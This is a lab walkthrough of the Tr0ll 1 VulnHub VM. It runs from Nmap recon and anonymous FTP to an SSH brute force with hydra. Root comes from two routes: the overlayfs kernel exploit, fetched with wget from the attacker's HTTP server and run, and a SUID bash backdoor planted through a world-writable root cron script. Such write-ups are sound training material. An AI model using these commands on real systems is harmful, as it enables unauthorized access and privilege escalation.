# Tr0ll 1 (VulnHub) — Walkthrough

**Author:** Pratham Brahmbhatt · **Date:** 2 December 2026
**Target:** Tr0ll 1 (VulnHub) — Ubuntu 14.04.1 LTS, kernel 3.13.0-32-generic (32-bit)
**Attacker:** Kali Linux 2026.2 · **Network:** VirtualBox NAT Network (isolated lab)

> Lab write-up for an intentionally vulnerable VM, done in my own isolated lab. The flag is not included.

## Attack chain

1. Nmap finds FTP (vsftpd 3.0.2), SSH and HTTP (Apache 2.4.7).
2. Anonymous FTP gives `lol.pcap`, which leaks the hidden web directory `sup3rs3cr3tdirlol`.
3. That directory holds the `roflmao` binary, which points to `/0x0856BF/`.
4. `/0x0856BF/` holds a username list and a folder whose file *name* is the password.
5. SSH login as `overflow`.
6. Overlayfs kernel exploit (CVE-2015-1328, EDB 37292) gives root.

## 1. Lab setup

Tr0ll ships as a VMware VM, so the `.vmdk` was attached to a new VirtualBox VM
(Linux / Ubuntu 32-bit, 1 GB RAM) on the same NAT Network as Kali.

| Host | IP | Role |
| --- | --- | --- |
| Kali | 192.168.2.5 | Attacker |
| Tr0ll 1 | 192.168.2.13 | Target |

If the VM gets no DHCP lease, boot with `rw init=/bin/bash`, delete
`/etc/udev/rules.d/70-persistent-net.rules`, and reboot.

## 2. Reconnaissance

```bash
nmap -sn 192.168.2.0/24
nmap -sV -sC -A -p- 192.168.2.13
```

| Port | Service | Notes |
| --- | --- | --- |
| 21/tcp | FTP | vsftpd 3.0.2, anonymous login allowed |
| 22/tcp | SSH | OpenSSH (Ubuntu), legacy host keys |
| 80/tcp | HTTP | Apache 2.4.7; `robots.txt` disallows `/secret` (troll image) |

## 3. Enumeration

```bash
ftp 192.168.2.13          # anonymous
ftp> get lol.pcap
wireshark lol.pcap        # Follow TCP Stream → mentions sup3rs3cr3tdirlol
wget http://192.168.2.13/sup3rs3cr3tdirlol/roflmao
file roflmao              # ELF 32-bit, not stripped
strings roflmao | grep -i find   # "Find address 0x0856BF to proceed"
```

The "address" is a web path.

## 4. Initial access

```bash
curl http://192.168.2.13/0x0856BF/good_luck/which_one_lol.txt                 # usernames
curl http://192.168.2.13/0x0856BF/this_folder_contains_the_password/Pass.txt  # troll text
hydra -L which_one_lol.txt -p Pass.txt ssh://192.168.2.13 -t 4                # hit: overflow
ssh -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa overflow@192.168.2.13
python -c 'import pty; pty.spawn("/bin/bash")'
```

The file's contents are a decoy. Its **name**, `Pass.txt`, is the password.
A root cron job kills SSH sessions every few minutes, so reconnect when you get dropped.

## 5. Privilege escalation

**Overlayfs (CVE-2015-1328, EDB 37292):**

```bash
# Kali
searchsploit -m 37292 && python3 -m http.server 8000
# Tr0ll
cd /tmp && wget http://192.168.2.5:8000/37292.c
gcc 37292.c -o ofs && ./ofs
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
id   # uid=0(root)
cat /root/proof.txt
```

**Alternative (intended) route:** `/lib/log/cleaner.py` is world-writable and runs as root every 2 minutes.

```bash
echo -e '#!/usr/bin/env python\nimport os\nos.system("cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb")' > /lib/log/cleaner.py
/tmp/rb -p
```

## 6. Cleanup

```bash
rm -f /etc/ld.so.preload /tmp/ofs-lib.so /tmp/ofs /tmp/37292.c
```

## Issues hit and fixes

| Issue | Cause | Fix |
| --- | --- | --- |
| "no matching host key type found" | Box offers only ssh-rsa/ssh-dss | `-o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa` |
| "Permission denied" on every SSH try | Mistyped username | Use the exact name from the list |
| `cat roflmao` printed garbage | It's an ELF binary | `strings` or run it |
| "cat: not found" in root shell | Exploit's `sh` has no PATH | `export PATH=...` |

## Lessons learned

- Anonymous FTP and stray packet captures are high-value loot.
- Read file and folder names literally.
- Check `uname -a` against `searchsploit` early; old kernels are often a one-step path to root.
- World-writable scripts run by root's cron make for a quieter privilege escalation.
